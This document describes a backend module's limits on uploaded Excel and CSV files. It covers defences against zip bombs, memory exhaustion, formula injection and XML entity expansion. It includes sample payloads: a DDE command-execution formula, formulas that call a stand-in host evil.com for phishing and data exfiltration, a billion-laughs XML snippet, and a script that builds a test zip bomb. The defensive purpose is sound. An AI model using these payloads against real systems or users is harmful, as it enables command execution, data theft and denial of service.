# File Processing Security Limits

## Overview

**Security Risk:** File uploads can be weaponized for:
- **Decompression bombs** (zip bombs) - small files that expand to gigabytes
- **Memory exhaustion** - oversized spreadsheets consuming all RAM
- **Formula injection** - malicious Excel formulas executing on export
- **XML entity expansion** - XXE attacks in XLSX files
- **Resource exhaustion** - processing timeouts and CPU spikes

**Solution:** Enforce strict limits on file size, structure, and content before processing.

---

## Security Limits

### File Size Limits

| Limit | Default | Description |
|-------|---------|-------------|
| `MAX_UPLOAD_SIZE_MB` | 50 MB | Maximum uploaded file size |
| `MAX_UNCOMPRESSED_SIZE_MB` | 500 MB | Maximum size after decompression (zip bomb protection) |
| `MAX_COMPRESSION_RATIO` | 100:1 | Maximum compressed:uncompressed ratio |

### Spreadsheet Limits

| Limit | Default | Description |
|-------|---------|-------------|
| `MAX_SPREADSHEET_ROWS` | 100,000 | Maximum rows per sheet |
| `MAX_SPREADSHEET_COLUMNS` | 500 | Maximum columns per sheet |
| `MAX_SPREADSHEET_CELLS` | 10,000,000 | Total cells (rows × columns) |
| `MAX_WORKBOOK_SHEETS` | 50 | Maximum sheets in workbook |

### Content Limits

| Limit | Default | Description |
|-------|---------|-------------|
| `max_cell_length` | 10,000 | Maximum characters per cell |
| `max_sheet_name_length` | 255 | Maximum sheet name length |

---

## Attack Vectors Mitigated

### 1. Decompression Bomb (Zip Bomb)

**Attack:** Excel files (.xlsx) are ZIP archives. Attacker uploads tiny file that expands to gigabytes when decompressed, causing memory exhaustion and server crash.

**Example:**
```
Compressed: 10 KB
Uncompressed: 50 GB (5000:1 ratio)
Result: Server runs out of memory
```

**Mitigation:**
- Check uncompressed size before full extraction
- Enforce maximum compression ratio (100:1)
- Reject files exceeding `MAX_UNCOMPRESSED_SIZE_MB`

**Implementation:**
```python
from app.core.file_security import check_decompression_bomb

check_decompression_bomb(uploaded_bytes)
# Raises HTTPException if zip bomb detected
```

---

### 2. Memory Exhaustion Attack

**Attack:** Upload spreadsheet with millions of rows/columns. Pandas loads entire file into RAM, consuming all memory.

**Example:**
```
Spreadsheet: 500,000 rows × 1,000 columns = 500M cells
Memory usage: ~15 GB RAM
Result: Server runs out of memory, crashes
```

**Mitigation:**
- Check dimensions before full load
- Enforce `MAX_SPREADSHEET_ROWS`, `MAX_SPREADSHEET_COLUMNS`, `MAX_SPREADSHEET_CELLS`
- Reject oversized spreadsheets

**Implementation:**
```python
from app.core.file_security import validate_spreadsheet_size

validate_spreadsheet_size(df, sheet_name="tenders")
# Raises HTTPException if limits exceeded
```

---

### 3. Formula Injection Attack

**Attack:** Insert malicious Excel formulas in cells. When exported and opened in Excel, formulas execute arbitrary commands.

**Example:**
```excel
=cmd|'/c calc'!A1          # Windows: Launch calculator
=HYPERLINK("http://evil.com","Click")  # Phishing
@SUM(INDIRECT("http://evil.com"))  # Data exfiltration
```

**Mitigation:**
- Escape formulas starting with `=`, `+`, `-`, `@`
- Prefix with single quote: `'=SUM(A1)`
- Sanitize all cell values

**Implementation:**
```python
from app.core.file_security import sanitize_cell_value

safe_value = sanitize_cell_value("=SUM(A1:A100)")
# Returns: "'=SUM(A1:A100)" (escaped)
```

---

### 4. XML Entity Expansion (XXE)

**Attack:** XLSX files contain XML. Attacker embeds malicious entities that expand exponentially, consuming CPU/memory.

**Example XML:**
```xml
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  ...
]>
<data>&lol9;</data>  <!-- Expands to gigabytes -->
```

**Mitigation:**
- Pandas/openpyxl have built-in XXE protection
- Enforce decompression limits as backup
- Reject malformed XML

---

### 5. Resource Exhaustion

**Attack:** Upload valid but extremely large file that takes minutes to process, tying up server resources.

**Mitigation:**
- Enforce file size limits (50 MB default)
- Set processing timeouts (60-120 seconds)
- Use async processing for large files
- Rate limit upload endpoints

---

## Usage

### Safe File Reading

#### Excel Files

```python
from app.core.file_security import safe_read_excel

# Read with all security checks
df = safe_read_excel(uploaded_bytes, sheet_name="tenders")
# - Checks for zip bombs
# - Validates workbook structure
# - Checks sheet dimensions
# - Sanitizes cell values
```

#### CSV Files

```python
from app.core.file_security import safe_read_csv

# Read with all security checks
df = safe_read_csv(uploaded_bytes)
# - Validates CSV structure
# - Checks dimensions
# - Sanitizes cell values
```

---

### Individual Security Checks

#### Check Decompression Bomb

```python
from app.core.file_security import check_decompression_bomb

check_decompression_bomb(file_content)
# Raises HTTPException 413 if zip bomb detected
```

#### Validate Spreadsheet Size

```python
from app.core.file_security import validate_spreadsheet_size

df = pd.read_excel(file)
validate_spreadsheet_size(df, sheet_name="tenders")
# Raises HTTPException 413 if limits exceeded
```

#### Validate Workbook Structure

```python
from app.core.file_security import validate_workbook_structure

validate_workbook_structure(file_content)
# Raises HTTPException if too many sheets or invalid structure
```

#### Sanitize Cell Value

```python
from app.core.file_security import sanitize_cell_value

safe_value = sanitize_cell_value(raw_cell_value)
# - Escapes formula injection
# - Truncates oversized strings
# - Returns None for empty/NA values
```

---

### Custom Limits

```python
from app.core.file_security import FileSecurityLimits, safe_read_excel

# Define custom limits for specific use case
custom_limits = FileSecurityLimits(
    max_rows=50_000,  # Stricter than default
    max_columns=100,
    max_uncompressed_size_mb=250
)

df = safe_read_excel(uploaded_bytes, limits=custom_limits)
```

---

## Configuration

### Environment Variables

```bash
# .env file
MAX_SPREADSHEET_ROWS=100000
MAX_SPREADSHEET_COLUMNS=500
MAX_SPREADSHEET_CELLS=10000000
MAX_WORKBOOK_SHEETS=50
MAX_UNCOMPRESSED_SIZE_MB=500
MAX_COMPRESSION_RATIO=100.0
```

### Docker Compose

```yaml
services:
  backend:
    environment:
      - MAX_SPREADSHEET_ROWS=100000
      - MAX_SPREADSHEET_COLUMNS=500
      - MAX_UNCOMPRESSED_SIZE_MB=500
      - MAX_COMPRESSION_RATIO=100.0
```

---

## Error Messages

### Decompression Bomb Detected

```json
{
  "detail": "Decompression bomb detected: Archive expands to 5000.0 MB. Maximum allowed: 500 MB."
}
```

**Status:** 413 Request Entity Too Large

---

### Excessive Rows

```json
{
  "detail": "Sheet 'tenders' has 150,000 rows, exceeding maximum of 100,000. Please split into multiple files or reduce data size."
}
```

**Status:** 413 Request Entity Too Large

---

### Excessive Columns

```json
{
  "detail": "Sheet 'bids' has 750 columns, exceeding maximum of 500. Please remove unnecessary columns."
}
```

**Status:** 413 Request Entity Too Large

---

### Excessive Cells

```json
{
  "detail": "Sheet 'data' has 15,000,000 cells (30,000 × 500), exceeding maximum of 10,000,000. Please reduce data size."
}
```

**Status:** 413 Request Entity Too Large

---

### Too Many Sheets

```json
{
  "detail": "Workbook contains 75 sheets, exceeding maximum of 50. Please reduce number of sheets."
}
```

**Status:** 413 Request Entity Too Large

---

### High Compression Ratio

```json
{
  "detail": "Decompression bomb detected: Compression ratio 250.0:1 exceeds maximum allowed 100.0:1. This file may be malicious."
}
```

**Status:** 400 Bad Request

---

## Performance Impact

### Overhead

| Check | Overhead | When |
|-------|----------|------|
| Decompression check | ~50-100ms | Before parsing |
| Workbook structure | ~20-50ms | Before parsing |
| Dimension validation | ~5-10ms | After loading |
| Cell sanitization | ~0.1ms per cell | During load |

**Total overhead:** ~100-200ms for typical files (< 1% of processing time)

---

## Testing

### Create Test Zip Bomb

```python
# DO NOT run in production!
import zipfile

with zipfile.ZipFile('zipbomb.xlsx', 'w', zipfile.ZIP_DEFLATED) as zf:
    # 100 MB of zeros compresses to ~100 KB
    zf.writestr('xl/worksheets/sheet1.xml', '0' * 100_000_000)

# This will be rejected by check_decompression_bomb()
```

### Test Large Spreadsheet

```python
import pandas as pd

# Create 200k row spreadsheet (exceeds 100k limit)
df = pd.DataFrame({'col1': range(200_000)})
df.to_excel('large.xlsx', index=False)

# This will be rejected by validate_spreadsheet_size()
```

### Test Formula Injection

```python
# These values will be escaped:
test_values = [
    "=SUM(A1:A100)",
    "+2+2",
    "-1",
    "@SUM(INDIRECT('C1'))",
]

for val in test_values:
    safe = sanitize_cell_value(val)
    assert safe.startswith("'")  # Escaped
```

---

## Migration Guide

### Update Existing Code

**Before:**
```python
df = pd.read_excel(io.BytesIO(file_content), sheet_name="tenders")
```

**After:**
```python
from app.core.file_security import safe_read_excel

df = safe_read_excel(file_content, sheet_name="tenders")
```

---

### Update Ingest Endpoints

Replace manual checks with security module:

```python
# Old code
content = await file.read()
df = pd.read_excel(io.BytesIO(content))

# New code
from app.core.file_security import safe_read_excel

content = await file.read()
df = safe_read_excel(content, sheet_name="tenders")
```

---

## Monitoring

### Log Security Events

```python
import logging

logger = logging.getLogger(__name__)

try:
    check_decompression_bomb(file_content)
except HTTPException as e:
    logger.warning(f"Security check failed: {e.detail}")
    raise
```

### Metrics to Track

- Number of files rejected (by reason)
- Average file size processed
- Maximum compression ratios seen
- Cell sanitization count
- Processing time by file size

---

## Best Practices

✅ **DO:**
- Always use `safe_read_excel()` / `safe_read_csv()`
- Log security violations
- Return user-friendly error messages
- Test with malicious files in staging
- Monitor rejection rates

❌ **DON'T:**
- Bypass security checks for "trusted" users
- Increase limits without security review
- Process files synchronously in production
- Store uploaded files indefinitely
- Disable sanitization for performance

---

## References

- [OWASP File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html)
- [Zip Bomb Wikipedia](https://en.wikipedia.org/wiki/Zip_bomb)
- [Excel Formula Injection](https://owasp.org/www-community/attacks/CSV_Injection)
- [XML External Entity (XXE)](https://owasp.org/www-community/vulnerabilities/XML_External_Entity_(XXE)_Processing)

---

**Document Version:** 1.0  
**Last Updated:** August 31, 2026  
**Security Classification:** Internal Use
